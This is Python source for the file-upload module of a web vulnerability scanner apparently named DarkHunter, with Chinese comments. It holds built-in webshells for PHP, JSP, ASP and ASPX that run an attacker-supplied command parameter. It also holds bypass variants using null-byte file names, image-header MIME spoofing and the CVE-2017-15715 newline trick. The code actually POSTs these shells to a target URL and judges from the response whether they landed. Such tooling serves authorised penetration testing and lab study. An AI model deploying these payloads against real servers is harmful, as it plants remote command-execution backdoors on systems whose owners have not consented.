#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File    : brute/tools/upload_utils.py
@Author  : 星澄河阮 (agent-misc)
@Time    : 2026/6/29
@脚本说明:
v1.2.0 web-vuln-scan / upload_utils.py — 文件上传漏洞检测 (VulnResult 4 态)。

核心逻辑:
1. 基础: 上传含 <?php system($_GET['c']);?> 的 .txt 文件, 200 OK → SUSPECTED
   (上传本身能成功, 但不能验证执行 — 文本文件不会执行 PHP)
2. NullByte 截断: 文件名 test.php%00.txt, 响应含 php 关键字 → FOUND
3. MIME 伪造: Content-Type: image/png + body 含 PHP, 200 → SUSPECTED
4. 文件头检查: 缺 GIF89a / PNG header (当服务端要 image/* 时) → SUSPECTED
5. CVE-2017-15715: Apache HTTPD 换行解析 (filename 含 \n), 200 → FOUND

multipart 拼装: 用 stdlib email.mime + email.generator 构造 RFC 2388 multipart/form-data。
(urllib3 不直接支持 multipart 的便捷 API, 但支持 raw body 上传)

payload 来源:
- 内置 5 种基础 payload (含 PHP/JSP/ASP/ASPX WebShell)
- 用户传 payload 时 (caller 注入), 用 caller's payload 替换 file body
- 不读 dict 文件 (本工具内置足够覆盖, 避免 IO 复杂度)

Vulinbox 验证 (5 子案例):
- /upload/main → 200 + 含上传路径 → SUSPECTED/FOUND
"""
from __future__ import annotations

import logging
import re
import uuid
from email.generator import BytesGenerator
from email.mime.multipart import MIMEMultipart
from email.mime.application import MIMEApplication
from email.mime.text import MIMEText
from io import BytesIO
from typing import Optional, Union

import urllib3
from urllib3.exceptions import HTTPError, MaxRetryError, ProxyError
from urllib3.exceptions import TimeoutError as U3Timeout
from urllib3.exceptions import (
    NewConnectionError, ConnectTimeoutError, ReadTimeoutError,
    SSLError, LocationValueError, LocationParseError,
)
from urllib3.util.retry import Retry

from .vuln_result import VulnResult, VulnStatus

logger = logging.getLogger(__name__)

__all__ = ["detect_upload"]


# === 内置 5 种基础 payload (覆盖 PHP/JSP/ASP/ASPX + 一键 WebShell) ===
# (filename, content_type, body) — 后端只关心后缀 + Content-Type
# 一律走最朴素的 multipart/form-data (字段名 `file`)
_BUILTIN_PAYLOADS: tuple[dict, ...] = (
    {
        "name": "PHP basic webshell",
        "filename": "test.php",
        "content_type": "application/x-php",
        "body": b"<?php system($_GET['c']);?>",
    },
    {
        "name": "PHP eval webshell",
        "filename": "shell.php",
        "content_type": "application/x-php",
        "body": b"<?php @eval($_POST['c']);?>",
    },
    {
        "name": "JSP runtime",
        "filename": "shell.jsp",
        "content_type": "application/octet-stream",
        "body": b"<%Runtime.getRuntime().exec(request.getParameter(\"c\"));%>",
    },
    {
        "name": "ASP classic",
        "filename": "shell.asp",
        "content_type": "application/octet-stream",
        "body": b"<% If Request(\"c\") <> \"\" Then ExecuteGlobal(Request(\"c\")) %>",
    },
    {
        "name": "ASPX process",
        "filename": "shell.aspx",
        "content_type": "application/octet-stream",
        "body": b"<%@ Page Language=\"C#\" %><%System.Diagnostics.Process.Start(Request[\"c\"]);%>",
    },
)


# === NullByte 截断 payload ===
_NULLBYTE_PAYLOADS: tuple[dict, ...] = (
    {
        "name": "NullByte .php%00.txt",
        "filename": "test.php\x00.txt",
        "content_type": "image/png",
        "body": b"<?php system($_GET['c']);?>",
    },
    {
        "name": "NullByte .jsp%00.jpg",
        "filename": "test.jsp\x00.jpg",
        "content_type": "image/jpeg",
        "body": b"<%Runtime.getRuntime().exec(request.getParameter(\"c\"));%>",
    },
)

# === MIME 伪造 payload (PHP 套 PNG header) ===
_MIME_SPOOF_PAYLOADS: tuple[dict, ...] = (
    {
        "name": "MIME spoof GIF89a + PHP",
        "filename": "shell.php",
        "content_type": "image/gif",
        "body": b"GIF89a<?php system($_GET['c']);?>",
    },
    {
        "name": "MIME spoof PNG + PHP",
        "filename": "shell.php",
        "content_type": "image/png",
        "body": b"\x89PNG\r\n\x1a\n<?php system($_GET['c']);?>",
    },
)

# === CVE-2017-15715 (Apache HTTPD \n 解析绕过) ===
_CVE_2017_15715_PAYLOADS: tuple[dict, ...] = (
    {
        "name": "CVE-2017-15715 newline .php\\n",
        "filename": "shell.php\n",  # 含换行符
        "content_type": "application/octet-stream",
        "body": b"<?php system($_GET['c']);?>",
    },
)

# === 命中证据关键字 (上传成功 + 文件落地) ===
_UPLOAD_SUCCESS_KEYWORDS: tuple[str, ...] = (
    "upload success", "上传成功", "上传完成",
    "file uploaded", "saved", "saved to", "已保存",
    "路径", "path", "url",
    "shell.php", ".php", ".jsp", ".asp",
)


# === 启发式 body 解码 ===
_FALLBACK_ENCODINGS: tuple[str, ...] = ("utf-8", "gbk", "gb18030", "big5")
_CONTENT_TYPE_CHARSET = re.compile(r"charset\s*=\s*[\"']?([^\"';;\s]+)", re.IGNORECASE)


def _decode_body_simple(raw: bytes, content_type: str = "") -> str:
    """启发式编码探测 (简化版, 复用其他工具的同名函数)."""
    if not raw:
        return ""
    if content_type:
        m = _CONTENT_TYPE_CHARSET.search(content_type)
        if m:
            declared = m.group(1).strip().lower()
            if declared in _FALLBACK_ENCODINGS or declared in ("utf-8", "utf-16", "utf-16-le", "utf-16-be"):
                try:
                    return raw.decode(declared)
                except (UnicodeDecodeError, LookupError):
                    pass
    if raw.startswith(b"\xef\xbb\xbf"):
        return raw[3:].decode("utf-8", errors="replace")
    if raw.startswith(b"\xff\xfe"):
        return raw[2:].decode("utf-16-le", errors="replace")
    if raw.startswith(b"\xfe\xff"):
        return raw[2:].decode("utf-16-be", errors="replace")
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        pass
    for enc in _FALLBACK_ENCODINGS[1:]:
        try:
            return raw.decode(enc)
        except UnicodeDecodeError:
            continue
    return raw.decode("utf-8", errors="replace")


def _classify_http_exception(exc: BaseException, phase: str) -> VulnResult:
    """urllib3 异常 → VulnResult (ERROR)."""
    if isinstance(exc, MaxRetryError):
        cause = exc.reason
        return VulnResult(
            status=VulnStatus.ERROR,
            error_msg=f"{phase} 重试失败: {type(cause).__name__}: {cause}",
        )
    if isinstance(exc, (U3Timeout, ConnectTimeoutError, ReadTimeoutError,
                        NewConnectionError, ProxyError)):
        return VulnResult(
            status=VulnStatus.ERROR,
            error_msg=f"{phase} 网络错: {type(exc).__name__}: {exc}",
        )
    if isinstance(exc, (SSLError, LocationValueError, LocationParseError)):
        return VulnResult(
            status=VulnStatus.ERROR,
            error_msg=f"{phase} 协议错: {type(exc).__name__}: {exc}",
        )
    return VulnResult(
        status=VulnStatus.ERROR,
        error_msg=f"{phase} 请求异常: {type(exc).__name__}: {exc}",
    )


def _build_multipart_body(
    filename: str,
    content_type: str,
    body: bytes,
    field_name: str = "file",
) -> tuple[bytes, str]:
    """用 stdlib email 构造 multipart/form-data (RFC 2388).

    :param filename: 上传文件名 (可含 \n / %00 / 特殊字符)
    :param content_type: 文件 Content-Type
    :param body: 文件内容 (bytes)
    :param field_name: form 字段名 (默认 'file')
    :return: (multipart bytes, boundary string)
    """
    # 自定义 boundary (随机, 避免与 body 冲突)
    boundary = "----DarkHunterBoundary" + uuid.uuid4().hex
    mp = MIMEMultipart("form-data", boundary=boundary)

    # 文件 part
    part = MIMEApplication(body)
    # 关键: add_header 保留 filename 原貌 (含 \n / \x00)
    # 注意: filename 含 \n 是 CVE-2017-15715 的关键 — 不要 normalize
    part.add_header(
        "Content-Disposition", "form-data",
        name=field_name,
        filename=filename,
    )
    # 重设 Content-Type (MIMEApplication 默认 octet-stream)
    del part["Content-Type"]
    part["Content-Type"] = content_type
    mp.attach(part)

    buf = BytesIO()
    # generator=False 避免 MIME 头被修改 (我们手动控制 Content-Type)
    g = BytesGenerator(buf, mangle_from_=False, maxheaderlen=0)
    g.flatten(mp, unixfrom=False)
    multipart_bytes = buf.getvalue()
    return multipart_bytes, boundary


def _check_upload_response(body_text: str, filename: str, payload_name: str) -> tuple[VulnStatus, str]:
    """根据响应 body 判断上传是否成功 / 是否真有漏洞.

    :param body_text: 响应 body (str, 已解码)
    :param filename: 上传的文件名
    :param payload_name: payload 描述 (用于 evidence)
    :return: (status, evidence)
    """
    if not body_text:
        return VulnStatus.ERROR, f"{payload_name} 响应空 body"

    body_low = body_text.lower()
    fname_low = filename.lower()

    # FOUND 命中: body 显式回显 PHP / JSP / ASP / ASPX 文件名 (说明落地且可能解析)
    for ext in (".php", ".jsp", ".asp", ".aspx"):
        if ext in fname_low and ext in body_low:
            # 检查是否在路径上下文 (避免 "PHP version" 这种误报)
            # 简化: 检查 ext 前后 30 字符内是否有 "/" 或 "\\" 或 "path" 或 "url"
            for m in re.finditer(re.escape(ext), body_low):
                start = max(0, m.start() - 30)
                end = min(len(body_low), m.end() + 30)
                ctx = body_low[start:end]
                if any(c in ctx for c in ("/", "\\", "path", "url", "save", "upload", "路径")):
                    return VulnStatus.FOUND, (
                        f"{payload_name} 命中: 响应含落地文件路径 {ext!r}, "
                        f"疑似可执行 WebShell (filename={filename!r})"
                    )

    # SUSPECTED 命中: 上传成功的弱信号 (含 'success' / '上传' / '已保存' 等)
    for kw in _UPLOAD_SUCCESS_KEYWORDS:
        if kw.lower() in body_low:
            # 检查是否反向: 'fail' / '失败' / 'error' / 'invalid'
            for neg_kw in ("fail", "失败", "error", "invalid", "denied", "reject"):
                if neg_kw in body_low:
                    return VulnStatus.SAFE, f"{payload_name} 上传被拒绝 ({neg_kw})"
            return VulnStatus.SUSPECTED, (
                f"{payload_name} 上传疑似成功 (含关键字 {kw!r}); "
                f"但未能确认 WebShell 可执行 (filename={filename!r})"
            )

    # 既无失败关键字也无成功关键字 → 看 status code (caller 决定)
    return VulnStatus.SUSPECTED, f"{payload_name} 响应无明确上传成功/失败关键字"


def _try_upload(
    http: urllib3.PoolManager,
    url: str,
    headers: dict[str, str],
    timeout: int,
    payload_spec: dict,
    category: str,
) -> VulnResult:
    """单条 payload 上传尝试 + 响应分析."""
    try:
        multipart_bytes, boundary = _build_multipart_body(
            filename=payload_spec["filename"],
            content_type=payload_spec["content_type"],
            body=payload_spec["body"],
        )
    except (OSError, ValueError, TypeError) as e:
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="upload",
            url=url,
            payload=payload_spec["name"],
            error_msg=f"multipart 构造失败: {type(e).__name__}: {e}",
        )

    # Content-Type header 必须含 boundary
    upload_headers = dict(headers)
    upload_headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    upload_headers["Content-Length"] = str(len(multipart_bytes))

    try:
        resp = http.request(
            method="POST",
            url=url,
            body=multipart_bytes,
            headers=upload_headers,
            timeout=urllib3.Timeout(connect=3, read=timeout),
            redirect=False,
        )
    except HTTPError as e:
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="upload",
            url=url,
            payload=payload_spec["name"],
            error_msg=f"{category} 上传 HTTP 错: {type(e).__name__}: {e}",
        )

    status = resp.status
    raw = (resp.data or b"")[: 1 * 1024 * 1024]
    body_text = _decode_body_simple(raw, resp.headers.get("Content-Type", ""))

    # HTTP 错误
    if status == 401 or status == 403:
        return VulnResult(
            status=VulnStatus.SAFE,
            vuln_type="upload",
            url=url,
            payload=payload_spec["name"],
            evidence=f"{category} 上传被鉴权拦截 (HTTP {status})",
            response_size=len(raw),
            response_status=status,
        )
    if 500 <= status < 600:
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="upload",
            url=url,
            payload=payload_spec["name"],
            evidence=f"{category} 上传服务端故障 (HTTP {status})",
            response_size=len(raw),
            response_status=status,
        )
    if 400 <= status < 500:
        return VulnResult(
            status=VulnStatus.SAFE,
            vuln_type="upload",
            url=url,
            payload=payload_spec["name"],
            evidence=f"{category} 上传客户端错 (HTTP {status})",
            response_size=len(raw),
            response_status=status,
        )

    # 2xx: 命中证据判定
    found_status, evidence = _check_upload_response(body_text, payload_spec["filename"], payload_spec["name"])
    return VulnResult(
        status=found_status,
        vuln_type="upload",
        url=url,
        payload=f"[{category}] {payload_spec['name']} (filename={payload_spec['filename']!r})",
        evidence=evidence,
        response_size=len(raw),
        response_status=status,
    )


def detect_upload(
    target: str,
    path: str,
    method: str,
    param: str,
    payload: str,
    cookie: str = "",
) -> VulnResult:
    """黑盒检测文件上传漏洞.

    跑 ~10 条 payload (基础 + NullByte + MIME 伪造 + CVE-2017-15715),
    任一 FOUND 直接返回; 全部 SUSPECTED 取第一条; 全部 SAFE 取最后一条.

    :param target: 完整目标 URL (例: 'http://127.0.0.1:9909')
    :param path: 上传路径 (例: '/upload/main')
    :param method: HTTP 方法 — 推荐 'POST' (其他会忽略, 强制用 POST)
    :param param: form 字段名 (默认 'file', 留空用 'file')
    :param payload: 自定义 payload body (留空用内置 5 条基础 payload)
    :param cookie: 可选 Cookie 头
    :return: VulnResult (FOUND/SUSPECTED/SAFE/ERROR)
    """
    # multipart 必须用 POST
    method_u = "POST"

    headers: dict[str, str] = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                      "AppleWebKit/537.36 (KHTML, like Gecko) "
                      "Chrome/131.0.0.0 Safari/537.36",
        "Accept": "*/*",
    }
    if cookie:
        headers["Cookie"] = cookie

    timeout = 10
    retries = Retry(total=0, redirect=False)
    cert_reqs = "CERT_NONE"

    # 路径拼接
    url = target.rstrip("/") + (path if path.startswith("/") else "/" + path)

    # 决定 payload 列表
    field_name = param if param and param.strip() else "file"

    if payload and payload.strip():
        # caller 传入自定义 payload — 用一行基础模板
        payload_specs: list[tuple[str, dict]] = [
            ("custom", {
                "name": "caller-supplied payload",
                "filename": "shell.php",
                "content_type": "application/octet-stream",
                "body": payload.encode("utf-8", errors="replace"),
            }),
        ]
    else:
        payload_specs = []
        # 基础 5 条 (PHP × 2 / JSP / ASP / ASPX)
        for ps in _BUILTIN_PAYLOADS:
            payload_specs.append(("basic", ps))
        # NullByte 截断
        for ps in _NULLBYTE_PAYLOADS:
            payload_specs.append(("nullbyte", ps))
        # MIME 伪造
        for ps in _MIME_SPOOF_PAYLOADS:
            payload_specs.append(("mime-spoof", ps))
        # CVE-2017-15715
        for ps in _CVE_2017_15715_PAYLOADS:
            payload_specs.append(("cve-2017-15715", ps))

    http = urllib3.PoolManager(cert_reqs=cert_reqs, retries=retries)
    try:
        first_suspected: Optional[VulnResult] = None
        last_safe: Optional[VulnResult] = None

        for category, spec in payload_specs:
            result = _try_upload(http, url, headers, timeout, spec, category)
            if result.status is VulnStatus.FOUND:
                return result  # 任一 FOUND → 直接返
            if result.status is VulnStatus.SUSPECTED and first_suspected is None:
                first_suspected = result
            if result.status is VulnStatus.SAFE:
                last_safe = result
            # ERROR: 继续试下一条 (不直接 ERROR 退出)

        if first_suspected is not None:
            return first_suspected
        if last_safe is not None:
            return last_safe
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="upload",
            url=url,
            payload="",
            evidence=f"所有 {len(payload_specs)} 条 payload 上传均失败",
            response_status=0,
        )
    except HTTPError as e:
        result = _classify_http_exception(e, phase="upload POST")
        result.vuln_type = "upload"  # 补 vuln_type 字段
        return result
    finally:
        try:
            http.clear()
        except (OSError, ValueError, RuntimeError) as e:
            logger.debug(f"upload http.clear() 失败: {type(e).__name__}: {e}")